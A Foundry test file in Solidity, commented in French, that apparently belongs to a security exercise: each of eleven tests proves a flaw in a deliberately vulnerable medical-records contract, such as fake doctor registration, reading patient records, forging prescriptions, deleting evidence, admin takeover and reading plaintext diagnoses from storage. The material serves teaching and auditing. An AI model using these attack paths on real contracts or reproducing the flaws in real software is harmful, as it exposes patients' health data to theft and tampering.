// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "forge-std/Test.sol";
import {MedSecure} from "../src/MedSecure_vulnerable.sol";
import {MedSecure_Attaquant, IMedSecure} from "../src/MedSecure_Attaquant.sol";

/// ÉTAPE 2 — Chaque test PROUVE qu'une faille est exploitable sur le contrat VULNÉRABLE.
/// Un test vert ici = l'attaque RÉUSSIT.
contract VulnerableTest is Test {
    MedSecure cible;
    MedSecure_Attaquant att;

    address admin = makeAddr("admin");
    address patient = makeAddr("patient");
    address medecin = makeAddr("medecin");   // médecin légitime
    event AccesAccorde(address patient, address professionnel, MedSecure.Role role);
    string constant SECRET = "Diagnostic: VIH negatif"; // 23 octets -> stockage « court » inline

    function setUp() public {
        vm.prank(admin);
        cible = new MedSecure();
        att = new MedSecure_Attaquant(address(cible));

        cible.enregistrerActeur(medecin, "Dr Legit", MedSecure.Role.Medecin);

        vm.prank(patient);
        cible.creerDossier("Alice Martin");
        vm.prank(patient);
        cible.accorderAcces(medecin);

        vm.prank(medecin);
        cible.ajouterDocument(patient, "Analyse sang", SECRET);
    }

    // helper : racine de dossiers[patient] (slot de `dossiers` = 2)
    function _base(address p) internal pure returns (uint256) {
        return uint256(keccak256(abi.encode(p, uint256(2))));
    }

    // ---------------- F1 ----------------
    function test_F1_autoProclamationMedecinEtHopital() public {
        att.attaqueF1_sAutoProclamerMedecin();
        (string memory nom, MedSecure.Role role, bool verifie) = cible.acteurs(address(att));
        assertEq(nom, "Dr Faux");
        assertEq(uint256(uint8(role)), uint256(uint8(MedSecure.Role.Medecin)));
        assertTrue(verifie, "auto-verifie sans aucun controle");

        att.attaqueF1_sAutoProclamerHopital();
        (, role,) = cible.acteurs(address(att));
        assertEq(uint256(uint8(role)), uint256(uint8(MedSecure.Role.Hopital)));
    }

    // ---------------- F2 ----------------
    function test_F2_lectureSansAutorisation() public {
        IMedSecure.Document[] memory docs = att.attaqueF2_volerDossier(patient);
        assertEq(docs.length, 1);
        assertEq(docs[0].contenu, SECRET, "l'attaquant lit le contenu en clair");
        assertEq(docs[0].auteur, medecin);
    }

    // ---------------- F3 ----------------
    function test_F3_fauxResultatDansDossierDeLaVictime() public {
        att.attaqueF3_fauxDocument(patient, "Ordonnance", "Morphine 500mg x10");
        MedSecure.Document[] memory docs = cible.lireDocuments(patient);
        assertEq(docs.length, 2);
        assertEq(docs[1].auteur, address(att));
        assertEq(docs[1].titre, "Ordonnance");
    }

    function test_F3_bis_ecritureDansDossierInexistant() public {
        address fantome = makeAddr("fantome");
        att.attaqueF3_fauxDocument(fantome, "Spam", "x");
        assertEq(cible.lireDocuments(fantome).length, 1, "documents ajoutes sans dossier");
    }

    // ---------------- F4 ----------------
    function test_F4_suppressionDeDocument() public {
        att.attaqueF4_supprimerDocument(patient, 0);
        MedSecure.Document[] memory docs = cible.lireDocuments(patient);
        assertEq(docs.length, 1, "le tableau garde sa taille : trou silencieux");
        assertEq(docs[0].titre, "");
        assertEq(docs[0].contenu, "");
        assertEq(docs[0].auteur, address(0), "la preuve ET son auteur ont disparu");
    }

    // ---------------- F5 ----------------
    function test_F5_suppressionDossierEtAutorisationsResiduelles() public {
        bytes32 slotAcces = keccak256(abi.encode(medecin, _base(patient) + 3));
        assertEq(uint256(vm.load(address(cible), slotAcces)), 1, "acces accorde avant");

        att.attaqueF5_supprimerDossier(patient);

        (string memory nom, address proprio) = cible.dossiers(patient);
        assertEq(nom, "");
        assertEq(proprio, address(0));
        assertEq(cible.lireDocuments(patient).length, 0, "historique medical perdu");
        // delete sur un struct NE vide PAS les mappings : l'autorisation survit
        assertEq(uint256(vm.load(address(cible), slotAcces)), 1, "autorisation fantome toujours active");
    }

    // ---------------- F6 ----------------
    function test_F6_deVerificationDuMedecinLegitime() public {
        att.attaqueF6_modifierVerification(medecin, false);
        (,, bool verifie) = cible.acteurs(medecin);
        assertFalse(verifie);
    }

    function test_F6_bis_autoVerification() public {
        att.attaqueF6_modifierVerification(address(att), true);
        (,, bool verifie) = cible.acteurs(address(att));
        assertTrue(verifie);
    }

    // ---------------- F7 ----------------
    function test_F7_priseDeControleAdministration() public {
        assertEq(cible.administrateur(), admin);
        att.attaqueF7_prendreAdministration();
        assertEq(cible.administrateur(), address(att));
    }

    // ---------------- F8 ----------------
    function test_F8_ecrasementDuDossier() public {
        att.preparerDossier("Nom initial");
        att.attaqueF8_creerDossier("Nom ecrase");     // aucune erreur : pas de controle d'existence
        (string memory nom, address proprio) = cible.dossiers(address(att));
        assertEq(nom, "Nom ecrase");
        assertEq(proprio, address(att));
    }

    // ---------------- F9 ----------------
    function test_F9_accesAUneAdresseNonEnregistreeEtDoublons() public {
        address inconnu = address(0xBEEF);
        vm.startPrank(patient);
        vm.expectEmit(false, false, false, true);
        emit AccesAccorde(patient, inconnu, MedSecure.Role.Aucun);
        cible.accorderAcces(inconnu);          // accepte : acteur inexistant
        cible.accorderAcces(address(0));       // accepte : adresse zero
        cible.accorderAcces(medecin);          // doublon : liste gonflee
        vm.stopPrank();
        uint256 longueur = uint256(vm.load(address(cible), bytes32(_base(patient) + 4)));
        assertEq(longueur, 4, "medecin(1) + inconnu + zero + doublon");
    }

    function test_F9_bis_retraitLaisseLaListe() public {
        vm.prank(patient);
        cible.retirerAcces(medecin);
        uint256 longueur = uint256(vm.load(address(cible), bytes32(_base(patient) + 4)));
        assertEq(longueur, 1, "l'entree reste dans listeAutorisations");
    }

    // ---------------- F10 ----------------
    function test_F10_aucuneTraceDeLecture() public {
        vm.recordLogs();
        att.attaqueF2_volerDossier(patient);
        Vm.Log[] memory logs = vm.getRecordedLogs();
        assertEq(logs.length, 0, "aucun evenement : le patient ne saura jamais qui a lu");
    }

    // ---------------- F11 ----------------
    function test_F11_contenuEnClairDansLeStockage() public {
        uint256 docsSlot = _base(patient) + 2;
        uint256 elem0 = uint256(keccak256(abi.encode(docsSlot)));
        bytes32 brut = vm.load(address(cible), bytes32(elem0 + 1));   // champ `contenu`
        bytes32 attendu = bytes32(bytes(SECRET)) | bytes32(uint256(23 * 2));
        assertEq(brut, attendu, "le texte medical est lisible directement dans le storage public");
    }
}
